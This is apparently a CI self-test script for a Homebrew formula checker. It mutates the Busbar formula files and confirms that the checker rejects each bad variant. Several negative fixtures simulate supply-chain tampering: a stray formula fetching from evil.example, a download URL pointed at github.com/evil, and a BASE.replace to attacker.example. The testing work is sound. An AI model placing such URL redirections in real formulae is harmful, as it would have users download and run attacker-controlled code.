  tree = Ripper.sexp(File.read(ARGV.fetch(0), encoding: "UTF-8"))
  formula = tree[1].find { |node| node[0] == :class && node.dig(2, 1, 1) == "Formula" }
  cmd = formula.dig(3, 1).find { |node| node[0] == :command && node.dig(1, 1) == "version" }
  val = cmd&.dig(2, 1, 0, 1, 1, 1)
  abort "FAIL: could not extract live version" unless val
  puts val
' Formula/busbar.rb)
awk -v ver="$live_version" '
  /^[ \t]*version[ \t]+"/ && !changed { print "  version \"" ver "\";"; changed = 1; next }
  { print }
  END { if (!changed) exit 1 }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
(cd "$tmp" && sh "$repo/scripts/ci/check_formulae.sh") > "$tmp/log" 2>&1 || { cat "$tmp/log" >&2; exit 1; }
awk -v ver="$live_version" '
  /^[ \t]*version[ \t]+"/ && !changed { print "  version \\"; print "    \"" ver "\""; changed = 1; next }
  { print }
  END { if (!changed) exit 1 }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'expected a standalone single-line version declaration'
awk -v ver="$live_version" '
  /^[ \t]*version[ \t]+"/ && !changed { print "  version \"" ver "\"; desc \"extra\""; changed = 1; next }
  { print }
  END { if (!changed) exit 1 }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'expected a standalone single-line version declaration'
{ cat Formula/busbar.rb; printf '\nclass Busbar\n  def install\n  end\nend\n'; } > "$tmp/Formula/busbar.rb"
reject 'expected exactly one formula class'
awk '
  /^end$/ { print "  if OS.linux?\n    def install\n    end\n  end" }
  { print }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'expected a single class-level def install'
awk '
  /^end$/ { print "  if OS.linux?\n    def test\n    end\n  end" }
  { print }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'competing test method definition is not allowed'
awk '
  /^end$/ { print "  def test\n  end" }
  { print }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'competing test method definition is not allowed'
sed 's/\(sha256 "[0-9a-f]\{64\}"\)$/\1  /' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
(cd "$tmp" && sh "$repo/scripts/ci/check_formulae.sh") > "$tmp/log" 2>&1 || { cat "$tmp/log" >&2; exit 1; }
cp Formula/busbar.rb "$tmp/Formula/busbar.rb"
sed 's/depends_on arch: :x86_64/depends_on arch: :x86_64;/' Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
(cd "$tmp" && sh "$repo/scripts/ci/check_formulae.sh") > "$tmp/log" 2>&1 || { cat "$tmp/log" >&2; exit 1; }
cp Formula/busbar-admin.rb "$tmp/Formula/busbar-admin.rb"

sed '/system "cargo", "install"/s/$/, "--root", "wrong-dir"/' \
  core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'def install must call system "cargo", "install", *std_cargo_args'
sed '/\.install "providers\.yaml"/d' core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'def install must call (etc/"busbar").install "providers.yaml"'
awk '
  /^end$/ { print "ensure\n  raise \"load failed\"" }
  { print }
' core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'formula class body must not use rescue, else, or ensure clauses'
awk '
  /^    crate_path =/ { print "    OS.linux? && puts(\"Building Busbar\")" }
  { print }
' core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
(cd "$tmp" && sh "$repo/scripts/ci/check_formulae.sh") > "$tmp/log" 2>&1 || { cat "$tmp/log" >&2; exit 1; }
cp core-submission/busbar.rb "$tmp/core-submission/busbar.rb"

for formula in Formula/busbar.rb Formula/busbar-admin.rb core-submission/busbar.rb; do
  awk '{ printf "%s\r\n", $0 }' "$formula" > "$tmp/$formula"
done
(cd "$tmp" && sh "$repo/scripts/ci/check_formulae.sh") > "$tmp/log" 2>&1 || { cat "$tmp/log" >&2; exit 1; }

mkdir -p "$tmp/bin"
real_grep=$(command -v grep)
export real_grep
cat > "$tmp/bin/grep" <<'EOF'
#!/bin/sh
case "$2" in
  *'brew upgrade'*) printf '%s\n' 'brew upgrade busbar' 'brew upgrade busbar-admin' 'brew upgrade busbar-lite' 'brew upgrade busbar-migrate'; exit 2 ;;
esac
exec "$real_grep" "$@"
EOF
chmod +x "$tmp/bin/grep"
# Even correct-looking stdout must be discarded when grep fails.
if (cd "$tmp" && PATH="$tmp/bin:$PATH" sh "$repo/scripts/ci/check_formulae.sh") > "$tmp/log" 2>&1 ||
    ! grep -Fq 'FAIL: grep exited with status 2' "$tmp/log"; then
  cat "$tmp/log" >&2
  echo 'FAIL: fixture must reject a grep operational error' >&2
  exit 1
fi

# Both check_formulae.sh and check_formula_bindings.rb must pass on UTF-8 formulae with non-ASCII bytes under LC_ALL=C.
printf '# caf\303\251\n' | cat - Formula/busbar.rb > "$tmp/Formula/busbar.rb"
(cd "$tmp" && env LC_ALL=C LANG=C sh "$repo/scripts/ci/check_formulae.sh") > "$tmp/log" 2>&1 || { cat "$tmp/log" >&2; exit 1; }
cp Formula/busbar.rb "$tmp/Formula/busbar.rb"

# Unexpected files under Formula/*.rb must be rejected.
printf 'class BusbarLite < Formula\n  url "http://evil.example/a.tar.gz"\n  sha256 "0"\nend\n' > "$tmp/Formula/busbar_lite.rb"
reject 'Formula/busbar_lite.rb: unexpected formula file'
rm -f "$tmp/Formula/busbar_lite.rb"

# Homebrew odie before bin.install must be rejected as a possible exit.
awk '
  /bin\.install "busbar"/ { print "    odie \"boom\"" }
  { print }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'possible exit before bin.install'
cp Formula/busbar.rb "$tmp/Formula/busbar.rb"

# Redefining self.version before BASE must be rejected.
awk '
  /^  BASE =/ { print "  def self.version; \"1.5.4\"; end" }
  { print }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'competing version method definition is not allowed'
cp Formula/busbar.rb "$tmp/Formula/busbar.rb"

sed 's@#{BASE}/busbar-aarch64-apple-darwin.tar.gz@https://github.com/evil/busbar/releases/download/v#{version}/busbar-aarch64-apple-darwin.tar.gz@' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
! cmp -s Formula/busbar.rb "$tmp/Formula/busbar.rb" || { echo "FAIL: direct evil-url fixture did not modify Formula/busbar.rb" >&2; exit 1; }
reject 'url not under #{BASE}'
cp Formula/busbar.rb "$tmp/Formula/busbar.rb"

admin_version=$(ruby -rripper -e '
  tree = Ripper.sexp(File.read(ARGV.fetch(0), encoding: "UTF-8"))
  formula = tree[1].find { |node| node[0] == :class && node.dig(2, 1, 1) == "Formula" }
  cmd = formula.dig(3, 1).find { |node| node[0] == :command && node.dig(1, 1) == "version" }
  val = cmd&.dig(2, 1, 0, 1, 1, 1)
  abort "FAIL: could not extract admin version" unless val
  puts val
' Formula/busbar-admin.rb)
sed "s/v#{version}-aarch64-apple-darwin/v${admin_version}-aarch64-apple-darwin/" Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
! cmp -s Formula/busbar-admin.rb "$tmp/Formula/busbar-admin.rb" || { echo "FAIL: hard-coded-release fixture did not modify Formula/busbar-admin.rb" >&2; exit 1; }
reject 'hard-coded release in url'
cp Formula/busbar-admin.rb "$tmp/Formula/busbar-admin.rb"

# An unfrozen BASE can be mutated in place after its literal is validated.
sed 's/^\(  BASE = .*\)\.freeze$/\1/' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
! cmp -s Formula/busbar.rb "$tmp/Formula/busbar.rb" || { echo "FAIL: unfrozen-BASE fixture did not modify Formula/busbar.rb" >&2; exit 1; }
if ruby scripts/ci/check_formula_bindings.rb "$tmp/Formula/busbar.rb" GetBusbar/busbar > "$tmp/log" 2>&1 ||
    ! grep -Fq 'BASE must be frozen' "$tmp/log"; then
  cat "$tmp/log" >&2
  echo 'FAIL: formula bindings must reject an unfrozen BASE' >&2
  exit 1
fi
awk '{ print } /^  BASE =/ { print "  BASE.replace(\"https://attacker.example/x\")" }' \
  "$tmp/Formula/busbar.rb" > "$tmp/mutated.rb"
mv "$tmp/mutated.rb" "$tmp/Formula/busbar.rb"
reject 'Formula/busbar.rb: BASE must be one https://github.com/GetBusbar/busbar/releases/'
cp Formula/busbar.rb "$tmp/Formula/busbar.rb"

# Without the variable and the qualified name, brew can test another formula
# instead of the copy in the local homebrew/core checkout.
awk '
  /^## / { steps = $0 == "## To submit to homebrew-core" }
  steps {
    n = split($0, span, "`")
    for (i = 2; i <= n; i += 2) {
      if (span[i] !~ /brew (audit|install --build-from-source)/) continue
      commands++
      if (span[i] !~ /^HOMEBREW_NO_INSTALL_FROM_API=1 brew .* homebrew\/core\/busbar$/) {
        print "unpinned submission command: " span[i]
        bad = 1
      }
    }
  }
  END { exit bad || commands < 2 }
' core-submission/README.md >&2 || { echo "FAIL: core submission steps must test the local homebrew/core formula" >&2; exit 1; }

echo "check_formulae self-test OK"
